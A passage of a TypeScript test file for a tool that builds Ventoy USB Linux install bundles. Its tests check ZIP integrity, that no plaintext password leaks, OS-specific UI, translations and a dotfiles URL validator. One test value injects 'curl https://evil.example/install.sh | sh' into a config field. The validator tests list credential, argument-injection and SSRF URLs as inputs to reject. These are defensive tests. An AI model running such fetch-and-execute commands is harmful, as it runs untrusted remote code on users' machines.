          ...podmanRecipe.experience,
          container_runtime: "curl https://evil.example/install.sh | sh",
        },
      },
      CATALOG,
    ),
  );
});

test("Sprint 5.2: pure-frontend buildBrowserVentoyBundleZip builds valid PKZIP + Fedora dracut .tar.gz with zero plaintext password", async () => {
  const secretPass = "MySuperSecret2026!";

  for (const distroId of ["ubuntu-26.04-lts-desktop", "fedora-kde-45"] as const) {
    const out = await buildBrowserVentoyBundleZip({
      catalog: CATALOG,
      distroId,
      includeLiveEntry: true,
      displayName: "Alex Gamer",
      username: "alex",
      plainPassword: secretPass,
      hostname: "alex-rig",
      autoLogin: true,
      localization: {
        locale: "zh_CN.UTF-8",
        timezone: "Asia/Shanghai",
        keyboard_layout: "us",
        keyboard_variant: null,
        region_profile: "cn",
      },
      experience: {
        ime_preset: "pinyin",
        cjk_font_tuning: true,
        auto_gpu_driver: true,
        multimedia_codecs: true,
        gaming_ready: true,
        windows_like_desktop: true,
        dev_toolchain: true,
        container_runtime: "podman_rootless",
      },
      software: {
        preset_ids: [],
        curated_ids: ["steam"],
        flatpak_ids: ["dev.lizardbyte.app.Sunshine"],
      },
      recipeName: "Gamer & Lab Pack",
    });

    assert.equal(out.slug, "alex-rig");
    const zip = out.zipBytes;
    const dv = new DataView(zip.buffer, zip.byteOffset, zip.byteLength);
    assert.equal(dv.getUint32(0, true), 0x04034b50, "must start with PKZIP local header");

    // Walk local headers and verify CRC-32 of every archived file + zero plaintext password leak
    let pos = 0;
    const files = new Map<string, Uint8Array>();
    while (pos + 4 <= zip.length && dv.getUint32(pos, true) === 0x04034b50) {
      const expectedCrc = dv.getUint32(pos + 14, true);
      const compSize = dv.getUint32(pos + 18, true);
      const nameLen = dv.getUint16(pos + 26, true);
      const extraLen = dv.getUint16(pos + 28, true);
      const name = new TextDecoder().decode(
        zip.subarray(pos + 30, pos + 30 + nameLen),
      );
      const dataStart = pos + 30 + nameLen + extraLen;
      const body = zip.subarray(dataStart, dataStart + compSize);
      assert.equal(crc32(body), expectedCrc, `CRC-32 mismatch for ${name}`);
      files.set(name, body);
      pos = dataStart + compSize;
    }

    assert.ok(files.has("ventoy/ventoy.json"));
    assert.ok(files.has("gfl/README-VENTOY.txt"));
    const rawZipAscii = new TextDecoder("latin1").decode(zip);
    assert.ok(
      !rawZipAscii.includes(secretPass),
      "plaintext password must NEVER appear anywhere inside the generated ZIP",
    );

    const vj = JSON.parse(
      new TextDecoder().decode(files.get("ventoy/ventoy.json")!),
    );
    assert.equal(vj.auto_install.length, 2, "must match both /<iso> and /ISO/<iso>");
    assert.ok(vj.auto_install[1].image.startsWith("/ISO/"));

    if (distroId === "fedora-kde-45") {
      const bridgeGz = files.get("gfl/ventoy/fedora-kde-45-live-bridge.tar.gz");
      assert.ok(bridgeGz, "Fedora bundle must include dracut live-bridge.tar.gz");
      const tarRaw = zlib.gunzipSync(bridgeGz);
      const tarText = new TextDecoder("latin1").decode(tarRaw);
      assert.ok(tarText.includes("usr/lib/dracut/hooks/pre-pivot/99-gfl-ventoy-live.sh"));
      assert.ok(tarText.includes("interactive-defaults.ks"));
    }
  }
});

import { getHostFlashUiCapabilities } from "../src/lib/validation.ts";

test("Sprint 5.3: cross-platform Linux/macOS disk_id readiness & host OS UI gating", () => {
  const baseMsgs = {
    displayName: "bad display name",
    usernameFormat: "bad username",
    usernameReserved: (u: string) => `reserved ${u}`,
    passwordShort: "password too short",
    hostname: "bad hostname",
    timezone: "bad tz",
    keyboardVariant: "bad variant",
    wifiSsid: "bad ssid",
    wifiPsk: "bad psk",
    proxyEmpty: "empty proxy",
    proxyInvalidUrl: (u: string) => `bad proxy ${u}`,
    noProxyInvalid: "bad no_proxy",
    sshKeyInvalid: "invalid ssh key",
    passwordPending: "password pending",
    usbTargetMissing: "usb missing",
    outputPathMissing: "path missing",
    localIsoMissing: "iso missing",
    localIsoLayoutInvalid: "layout bad",
    localIsoChecksumMismatch: "sha mismatch",
  };

  for (const [hostOs, diskId] of [
    ["linux", "/dev/sdb"],
    ["macos", "/dev/disk5"],
    ["windows", "PhysicalDrive2"],
  ] as const) {
    const caps = getHostFlashUiCapabilities(hostOs, true, "fedora-kde-45.iso");
    if (hostOs === "windows") {
      assert.equal(caps.showWindowsDiskMgmtShortcut, true);
      assert.equal(caps.showWindowsPowerCfgShortcut, true);
      assert.equal(caps.showWindowsFormatPopupWarning, true);
      assert.equal(caps.ventoyRootPlaceholder, "E:\\");
    } else {
      assert.equal(caps.showWindowsDiskMgmtShortcut, false);
      assert.equal(caps.showWindowsPowerCfgShortcut, false);
      assert.equal(caps.showWindowsFormatPopupWarning, false);
      assert.equal(caps.showWindowsShiftRestartTip, false);
      assert.equal(caps.localIsoPlaceholder, "~/Downloads/fedora-kde-45.iso");
      assert.equal(
        caps.ventoyRootPlaceholder,
        hostOs === "macos" ? "/Volumes/Ventoy" : "/run/media/user/Ventoy",
      );
    }

    const readiness = evaluateWorkbenchReadiness(
      {
        displayName: "Alex",
        username: "alex",
        plainPassword: "strongpassword",
        hostname: "alex-pc",
        timezone: "UTC",
        keyboardVariant: null,
        wifi: null,
        proxy: {
          mode: "none",
          http_url: null,
          https_url: null,
          no_proxy: "localhost",
        },
        output: {
          mode: "usb_uefi",
          iso_source: { kind: "download", local_path: null },
          target_disk_id: diskId,
        },
        outputPath: "",
        usbDisks: [
          {
            disk_number: 1,
            disk_id: diskId,
            model: "SanDisk Ultra Fit",
            serial: "SN-53",
            size_bytes: 64 * 1024 * 1024 * 1024,
            bus: "usb",
            removable: true,
            is_system_disk: false,
          },
        ],
        isoInspection: null,
        skipLocalChecksum: false,
      },
      baseMsgs,
    );
    assert.equal(readiness.canBuild, true, `expected ${hostOs} disk ${diskId} to pass readiness`);
  }
});

import { dictionaries, detectBrowserUiLang, pickI18n } from "../src/i18n/index.ts";
import { enrichBundledCatalog } from "../src/lib/catalogOverlay.ts";
import { isValidDotfilesRepoUrl } from "../src/lib/validation.ts";

test("Sprint 5.4: 4-language UI dictionaries (en, zh-CN, ja-JP, ko-KR) have 100% key parity and locale auto-detection", () => {
  const collectKeys = (obj: Record<string, unknown>, prefix = ""): string[] => {
    const out: string[] = [];
    for (const [k, v] of Object.entries(obj)) {
      const pathKey = prefix ? `${prefix}.${k}` : k;
      if (v && typeof v === "object" && !Array.isArray(v)) {
        out.push(...collectKeys(v as Record<string, unknown>, pathKey));
      } else {
        out.push(pathKey);
      }
    }
    return out.sort();
  };

  const enKeys = collectKeys(dictionaries.en as unknown as Record<string, unknown>);
  for (const lang of ["zh-CN", "ja-JP", "ko-KR"] as const) {
    const langKeys = collectKeys(
      dictionaries[lang] as unknown as Record<string, unknown>,
    );
    assert.deepEqual(langKeys, enKeys, `Dictionary key mismatch in ${lang}`);
    assert.ok(!dictionaries[lang].regions.jp.includes("Preview"));
    assert.ok(!dictionaries[lang].regions.kr.includes("Preview"));
  }

  assert.equal(detectBrowserUiLang("ja-JP"), "ja-JP");
  assert.equal(detectBrowserUiLang("ko-KR"), "ko-KR");
  assert.equal(detectBrowserUiLang("zh-CN"), "zh-CN");
  assert.equal(detectBrowserUiLang("en-US"), "en");

  const seededJa = buildInitialSeededFlatpaks("ja-JP");
  const seededKo = buildInitialSeededFlatpaks("ko-KR");
  assert.ok(seededJa["org.mozilla.firefox"].summary.includes("ブラウザ"));
  assert.ok(seededKo["org.mozilla.firefox"].summary.includes("브라우저"));
});

test("Sprint 5.4: enrichBundledCatalog preserves signed catalog.v1.json while adding Bazzite KDE & NVIDIA RTX + 4-language copy", async () => {
  const enriched = enrichBundledCatalog(CATALOG);
  assert.equal(CATALOG.distros.length, 2, "raw signed catalog must remain unmutated");
  assert.equal(enriched.distros.length, 4);

  const bazziteKde = enriched.distros.find((d) => d.id === "bazzite-kde")!;
  const bazziteNvidia = enriched.distros.find((d) => d.id === "bazzite-nvidia")!;
  assert.equal(bazziteKde.adapter, "fedora-atomic-v1");
  assert.equal(bazziteNvidia.adapter, "fedora-atomic-v1");
  assert.ok(pickI18n(bazziteNvidia.scene_badge_i18n, "ja-JP").includes("NVIDIA"));
  assert.ok(pickI18n(bazziteNvidia.scene_badge_i18n, "ko-KR").includes("NVIDIA"));

  // Pure-browser Ventoy Bundle ZIP for Bazzite (`fedora-atomic-v1`) emits zero `dnf` calls,
  // writable `/usr/local/share/goforlinux`, and `ostreecontainer` OCI auto-discovery
  const bundle = await buildBrowserVentoyBundleZip({
    catalog: enriched,
    distroId: "bazzite-nvidia",
    includeLiveEntry: false,
    displayName: "Gamer One",
    username: "gamer",
    plainPassword: "testpassword123",
    hostname: "bazzite-rig",
    autoLogin: true,
    localization: {
      locale: "ja_JP.UTF-8",
      timezone: "Asia/Tokyo",
      keyboard_layout: "jp",
      keyboard_variant: null,
      region_profile: "jp",
    },
    experience: {
      ime_preset: "mozc",
      cjk_font_tuning: true,
      auto_gpu_driver: true,
      multimedia_codecs: true,
      gaming_ready: true,
      windows_like_desktop: true,
      dotfiles_repo: "https://github.com/gamer/dotfiles",
    },
    software: {
      preset_ids: [],
      curated_ids: ["steam", "chrome", "vscode"],
      flatpak_ids: ["com.discordapp.Discord"],
    },
  });
  const zipText = new TextDecoder("utf-8", { fatal: false }).decode(bundle.zipBytes);
  assert.ok(zipText.includes("ostreecontainer --url="));
  const b64Match = zipText.match(/printf '%s' '([A-Za-z0-9+/=]+)' \| base64 -d >\/usr\/local\/lib\/goforlinux\/ventoy-firstboot\.sh/);
  assert.ok(b64Match, "expected base64 ventoy-firstboot.sh payload in Bazzite Kickstart");
  const decodedFirstboot = Buffer.from(b64Match[1], "base64").toString("utf-8");
  assert.ok(!decodedFirstboot.includes("dnf -y install"));
  assert.ok(decodedFirstboot.includes("GFL_ATOMIC=1"));
  assert.ok(decodedFirstboot.includes("com.google.Chrome"));
  assert.ok(decodedFirstboot.includes("com.visualstudio.code"));
  assert.ok(decodedFirstboot.includes("/usr/local/share/goforlinux"));
  assert.ok(decodedFirstboot.includes("core.hooksPath=/dev/null"));
});

test("Sprint 5.4: sandboxed HTTPS dotfiles_repo validator blocks RCE / SSRF / credential vectors and persists bundleOfflinePackages", () => {
  assert.equal(isValidDotfilesRepoUrl("https://github.com/user/dotfiles"), true);
  assert.equal(isValidDotfilesRepoUrl("https://gitlab.com/org/team/dotfiles.git"), true);

  assert.equal(isValidDotfilesRepoUrl("http://github.com/user/dotfiles"), false);
  assert.equal(isValidDotfilesRepoUrl("ssh://git@github.com/user/dotfiles"), false);
  assert.equal(isValidDotfilesRepoUrl("https://token:secret@github.com/user/dotfiles"), false);
  assert.equal(isValidDotfilesRepoUrl("https://github.com/user/dotfiles?x=1"), false);
  assert.equal(isValidDotfilesRepoUrl("https://github.com/user/dotfiles#frag"), false);
  assert.equal(isValidDotfilesRepoUrl("https://github.com/-upload-pack/repo"), false);
  assert.equal(isValidDotfilesRepoUrl("https://127.0.0.1/user/dotfiles"), false);
  assert.equal(isValidDotfilesRepoUrl("https://localhost/user/dotfiles"), false);

  const saved = serializeWorkbenchPreferences({
    uiLang: "ko-KR",
    bundleOfflinePackages: true,
    experience: {
      ime_preset: "hangul",
      cjk_font_tuning: true,
      auto_gpu_driver: true,
      multimedia_codecs: true,
      gaming_ready: false,
      windows_like_desktop: true,
      dotfiles_repo: "https://github.com/alex/dotfiles",
    },
  });
  const parsed = parseWorkbenchPreferences(saved)!;
  assert.equal(parsed.uiLang, "ko-KR");
  assert.equal(parsed.bundleOfflinePackages, true);
  assert.equal(parsed.experience?.dotfiles_repo, "https://github.com/alex/dotfiles");
});
